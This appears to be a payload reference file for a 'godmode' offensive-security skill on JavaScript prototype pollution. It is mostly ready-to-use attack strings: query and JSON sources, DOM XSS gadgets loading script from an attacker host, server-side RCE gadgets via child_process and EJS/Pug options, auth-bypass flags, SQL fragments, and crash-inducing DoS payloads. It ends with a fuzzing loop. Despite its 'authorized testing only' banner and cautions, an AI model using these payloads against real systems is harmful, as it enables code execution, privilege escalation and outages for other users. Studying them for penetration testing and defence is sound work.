# Prototype Pollution Payload Arsenal — `godmode-prototype-pollution`

Exhaustive source + gadget set. **Authorized testing only.** You almost always need a **source** (writes an attacker key onto a prototype) *and* a **gadget** (code that later reads that polluted property). `SKILL.md` carries the curated subset and methodology; this file is the long tail.

> Server-side PP is **stateful**: it changes the running process for every user until restart, and polluting broad properties (`toString`, `then`, `hasOwnProperty`) can crash the app. Pollute narrow, specific properties. Confirm RCE with an OAST callback before any real command.

---

## 1. Source vectors (where user input becomes object keys)

```text
# Query string (qs / express extended; Angular/jQuery param parsers)
?__proto__[x]=y
?__proto__.x=y
?constructor[prototype][x]=y
?a[__proto__][x]=y
# JSON body (server-side merges, config import, body-parser)
{"__proto__":{"x":"y"}}
{"constructor":{"prototype":{"x":"y"}}}
{"__proto__.x":"y"}                         # some path-set libs split on "."
{"a":{"__proto__":{"x":"y"}}}               # recursive-wrapper
# URL fragment (client-only; never sent to server)
#__proto__[x]=y
#constructor[prototype][x]=y
# Other shapes
form-urlencoded:  __proto__[x]=y
YAML/TOML config merged into options
```

### Vulnerable sink shapes to grep (source review)

```text
_.merge / _.mergeWith / _.defaultsDeep         (old lodash)
_.set / _.setWith / objectPath.set / dot-prop set
deep-extend / deepmerge / merge-deep / node.extend (unsafe versions)
Object.assign used recursively by hand
JSON.parse(x) then spread/merged into config/options
qs.parse(querystring)  with extended:true
hoek.applyToDefaults / Hoek.merge (older hapi)
```

---

## 2. Detection oracles

### Client-side (DOM)

```javascript
// inject ?__proto__[probe]=x then, in console, read off a FRESH object:
Object.prototype.probe      // "x" == polluted
({}).probe                  // "x"
const o={}; o.probe         // "x"  -- NOT the object you injected into
```

### Server-side (no console — use behavioural oracles)

```text
{"__proto__":{"json spaces":10}}   # Express: pretty-printed JSON responses appear (STRONGEST black-box oracle)
{"__proto__":{"status":510}}       # polluted numeric status reflected by some stacks
{"__proto__":{"statusCode":510}}
{"__proto__":{"content-type":"text/plain; x=y"}}   # response content-type changes
{"__proto__":{"canary":"ppcanary"}}# ppcanary appears on unrelated response objects
{"__proto__":{"exposedHeaders":"x"}} / {"__proto__":{"0":"x"}}  # try per-framework
```

Automate with Burp DOM Invader (client + server-side mode) and the server-side-prototype-pollution scanner extension.

---

## 3. Client-side PP → DOM XSS gadgets

Library-specific; confirm the library/version, then test its gadget (BlackFan's catalog is the reference).

```text
# Script / resource loaders
?__proto__[src]=data:,alert(document.domain)
?__proto__[url]=//attacker/x.js
?__proto__[baseURL]=//attacker        ?__proto__[base]=//attacker
# Sanitizer-disabling (then land otherwise-sanitised HTML)
?__proto__[sanitize]=false
?__proto__[ALLOW_SCRIPT]=true
?__proto__[allowedTags][0]=script     ?__proto__[allowedAttributes][...]=onerror
# Analytics / callbacks
?__proto__[hitCallback]=alert(document.domain)        # Google Analytics
# jQuery (old)
?__proto__[context]=<img/src/onerror=alert(1)>
?__proto__[div][0]=...
# Template/config-driven innerHTML sinks
?__proto__[template]=<img src=x onerror=alert(1)>
```

Fragment delivery (`#__proto__[...]`) is stealthier and works even when the server sanitises bodies.

---

## 4. Server-side PP → RCE gadgets

Always gate behind an OAST callback (`nslookup <id>.oast.site`) before any real command.

### child_process spawn/exec options (Silent Spring class)

```json
{"__proto__":{"shell":"node","argv0":"console.log(require('child_process').execSync('id')+'')//"}}
{"__proto__":{"shell":"/proc/self/exe"}}
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup <id>.oast.site')"]}}
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/environ"}}
{"__proto__":{"env":{"NODE_OPTIONS":"--inspect=0.0.0.0"}}}
```

### Template-engine compile-option gadgets

```json
// EJS — outputFunctionName / escapeFunction / localsName injected into the compiled function body
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('nslookup <id>.oast.site');//"}}
{"__proto__":{"escapeFunction":"1;return process.mainModule.require('child_process').execSync('id')"}}
{"__proto__":{"client":true,"escapeFunction":"..."}}
// Pug — compileDebug/self + injected source
{"__proto__":{"compileDebug":true,"self":true,"line":"process.mainModule.require('child_process').execSync('id')"}}
// Handlebars / Lodash _.template — analogous compile-time option sinks
{"__proto__":{"sourceURL":"\u2028\u2029process.mainModule.require('child_process').execSync('id')"}}
```

### Module-resolution / require gadgets

```text
{"__proto__":{"main":"/tmp/evil.js"}}               # influence module main resolution (version-dependent)
# require-cache / package.json "main" poisoning described in Silent Spring & GHunter
```

Gadget availability is **version-pinned** — enumerate with the GHunter/Dasty findings and the server-side scanner rather than assuming one is present.

---

## 5. Server-side PP → auth / logic / injection

```json
{"__proto__":{"isAdmin":true}}
{"__proto__":{"role":"admin"}}
{"__proto__":{"authenticated":true}}
{"__proto__":{"verified":true}}
{"__proto__":{"isPremium":true}}
{"__proto__":{"__defineGetter__":"..."}}            // accessor gadgets
// Pollute a property that becomes a query fragment / command arg:
{"__proto__":{"sort":"id;DROP ..."}}                // only where the key reaches a query builder -> see godmode-sqli
{"__proto__":{"limit":"1 UNION SELECT ..."}}
```

These fire when application code reads a property it assumes is absent/false. Map authz checks (`godmode-access-control`) to find truthy-flag gadgets.

---

## 6. DoS gadgets (report-only; can crash the process)

```json
{"__proto__":{"then":1}}             // breaks promise handling across the app
{"__proto__":{"toString":{}}}        // breaks string coercion
{"__proto__":{"length":0}}           // array-like confusion
```

Use these only to *demonstrate* availability on reversible targets; they break the running process for all users.

---

## 7. Tooling quick reference

```bash
# Client-side: Burp DOM Invader (enable, reload) auto-finds sources + scans gadgets.
# Server-side: DOM Invader server-side mode / "server-side-prototype-pollution" Burp extension.
ppmap   https://target/            # client-side PP source+gadget scanner
ppfuzz  -u https://target/         # fast Rust PP source fuzzer
# Manual server oracle loop:
for p in 'json spaces' status statusCode; do
  curl -s target -d "{\"__proto__\":{\"$p\":10}}" -H 'content-type: application/json'; done
```
